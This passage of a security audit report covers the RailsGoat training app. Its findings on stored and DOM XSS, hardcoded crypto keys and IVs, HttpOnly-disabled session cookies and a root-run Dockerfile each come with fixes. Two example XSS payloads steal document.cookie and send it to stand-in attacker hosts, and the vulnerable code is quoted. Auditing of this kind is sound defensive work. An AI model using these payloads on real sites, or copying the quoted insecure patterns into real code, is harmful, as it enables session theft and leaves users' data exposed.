- **Explanation**: The SSN is encrypted with AES-256-CBC but the ciphertext is stored without any message authentication code (no HMAC, no AEAD mode such as AES-GCM). If an attacker can write to `encrypted_ssn` (e.g., via a separate injection or a compromised write path), ciphertext manipulation and padding-oracle-style attacks against the unauthenticated CBC decryption become possible, potentially allowing plaintext recovery or corruption of stored SSNs without detection. Confidentiality-only encryption of highly sensitive PII should use an authenticated mode or an encrypt-then-MAC construction.

## app/views/layouts/shared/_header.html.erb

### [HIGH] Stored XSS via `html_safe` on user-controlled first name
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: `current_user.first_name` is attacker-controlled data (typically set at registration or via profile/account settings, and in RailsGoat it is also mass-assigned from user input). Calling `html_safe` on it marks the raw string as trusted HTML, bypassing Rails' automatic ERB output escaping. Any user who registers (or updates their account) with a first name such as `<script>fetch('//attacker/?c='+document.cookie)</script>` or `<img src=x onerror=alert(document.cookie)>` will have that payload rendered verbatim in the header of **every page** viewed while that user is authenticated. Because the header renders on all authenticated pages, the payload executes on every request for the victim, enabling session/cookie theft (if not HttpOnly), keylogging via injected event handlers, CSRF token exfiltration, or silent requests forged against the victim's session. A stored payload in the header is especially potent in social/retail-style flows where one user's data is rendered to another (e.g., admin reviewing accounts), giving the attacker JavaScript execution in the admin's session. The fix is to simply remove `.html_safe` — `<%= current_user.first_name %>` — letting ERB escape the output.

## app/views/sessions/new.html.erb

### [HIGH] DOM-based XSS via `location.hash` written with `document.write`
- **File**: `app/views/sessions/new.html.erb:89`
- **CWE**: CWE-79 (Cross-site Scripting, DOM-based)
- **Evidence**:
```html
<script>
  // support for multiple languages coming soon!
  try {
    var hashParam = location.hash.split("#")[1];
    if (hashParam) {
      var paramName = hashParam.split('=')[0];
      var paramValue = decodeURIComponent(hashParam.split('=')[1]);
      // VULNERABLE: Directly writing user input to DOM
      document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
    }
  } catch(err) {
    // Silently fail
  }
</script>
```
- **Explanation**: The fragment portion of the URL (`location.hash`) is fully attacker-controlled and is never sanitized or escaped before being concatenated into an HTML string and written to the document via `document.write`. An attacker can craft a malicious link such as:

  `https://metacorp.example/sessions/new#lang=<img src=x onerror=fetch('https://evil.example/?c='+document.cookie)>`

  When a victim clicks the link, the payload is decoded and injected into the DOM on the login page, executing arbitrary JavaScript in the context of the application origin. Since this is a login page, a successful XSS can steal session cookies (if not `HttpOnly`), harvest credentials typed into the login form by injecting a keylogger or swapping the form action, or perform actions as the victim after login. Even though the payload arrives via the URL fragment (not sent to the server), delivering the link to the victim is trivial (phishing email/chat), making this a real, exploitable DOM XSS.

## config/initializers/constants.rb

### [HIGH] Hardcoded cryptographic salt and IV committed to source code
- **File**: `config/initializers/constants.rb:2`
- **CWE**: CWE-798 / CWE-321
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"
```
- **Explanation**: The salt used to derive access tokens is a hardcoded string checked into the repository. Anyone with read access to the codebase (developers, leaked repo, public exposure, container image, git history) can recover it and forge or offline-brute-force access tokens derived from it. Secrets of this kind must be generated per-environment and supplied via a secrets manager or environment variables (e.g., Rails credentials), not stored in source.

### [HIGH] Hardcoded static initialization vector (IV) for symmetric encryption
- **File**: `config/initializers/constants.rb:4`
- **CWE**: CWE-329
- **Evidence**:
```
RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: A fixed IV reused across all encryption operations defeats the semantic security of block cipher modes such as CBC: encrypting identical plaintexts produces identical ciphertexts, and identical plaintext blocks leak patterns, enabling codebook-style attacks and, in some protocols, plaintext recovery or ciphertext manipulation. Additionally, the value is 27 bytes, which is not a valid AES block size (16 bytes); how it is truncated or padded downstream is attacker-influenceable. The IV must be randomly generated per encryption operation (it is not secret) and the key material must come from a secure secret store.

### [LOW] Suspiciously weak, non-random secret material
- **File**: `config/initializers/constants.rb:2-4`
- **CWE**: CWE-330
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"
RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: Both values are short, human-typed strings containing keyboard patterns (`ASDF`) rather than cryptographically random data. Even if moved out of source, they have insufficient entropy to serve as cryptographic keys/salts and should be replaced with values generated by a CSPRNG (e.g., `SecureRandom.random_bytes(32)`), sized appropriately for the algorithm used.

## config/initializers/key.rb

### [LOW] Hardcoded cryptographic key in source code
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```
  15  else
  16    KEY = "123456789101112123456789101112123456789101112"
  17  end
```
- **Explanation**: A cryptographic key is hardcoded directly in the source code and committed to the repository, rather than being loaded from a secrets store or environment variable. Any attacker with access to the source code (e.g., a public repository, leaked code, or a compromised developer workstation) learns the key and can forge/decrypt whatever data it protects (e.g., encrypted cookies, tokens, or messages derived from `KEY`), defeating the confidentiality and integrity guarantees of the crypto that relies on it. Impact is mitigated here because the constant is only defined when `Rails.env.production?` is false, so production deployments are not directly affected — but the insecure pattern is present in the codebase, and if the guard is ever removed or the constant referenced unconditionally, the hardcoded value would become a live production secret.

## config/initializers/session_store.rb

### [MEDIUM] Session cookie readable by JavaScript (HttpOnly disabled)
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The session store explicitly disables the `HttpOnly` flag (`httponly: false`), making the `_railsgoat_session` cookie accessible to JavaScript via `document.cookie`. Since Rails cookie-based sessions embed the (signed, but not encrypted) session data — including the user ID used for authentication — any successfully exploited XSS vulnerability anywhere in the application allows an attacker to exfiltrate the session cookie (e.g., to an attacker-controlled host) and hijack the victim's authenticated session without needing to interact with the victim again. The `HttpOnly` flag exists precisely to mitigate this; there is no legitimate reason for application JavaScript to read the session cookie. Additionally, no `secure: true` flag is set, so the cookie may also be transmitted over plain HTTP if any non-TLS endpoint is exposed, enabling network-level session theft.

## openshift-configs/Dockerfile

### [HIGH] End-of-life Ruby base image with known CVEs
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components)
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: Ruby 2.6.5 reached end-of-life in April 2022. This version and its bundled libraries (including OpenSSL) have multiple known CVEs that will never receive patches. An attacker can exploit known vulnerabilities in the runtime to achieve remote code execution or denial of service. The image should be upgraded to a currently supported Ruby version.

### [MEDIUM] Container runs as root (no USER directive)
- **File**: `openshift-configs/Dockerfile:1-10`
- **CWE**: CWE-250 (Execution with Unnecessary Privileges)
- **Evidence**:
```
FROM ruby:2.6.5
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
ADD Gemfile /myapp/Gemfile
ADD Gemfile.lock /myapp/Gemfile.lock
RUN bundle install --with=openshift
ADD . /myapp
RUN chgrp -R 0 /myapp \
  && chmod -R g+rwX /myapp
```
- **Explanation**: The Dockerfile lacks a `USER` directive, so the container's default user is root (UID 0). While OpenShift's default `restricted` SCC assigns a random non-root UID at runtime, if this image is ever deployed via plain Docker or standard Kubernetes (where no SCC enforces a random UID), the application process runs with full root privileges inside the container. A container escape or application-level RCE would then yield root-level access, significantly increasing impact. Adding `USER 1001` (or any non-zero UID) would enforce least privilege regardless of the orchestration platform.
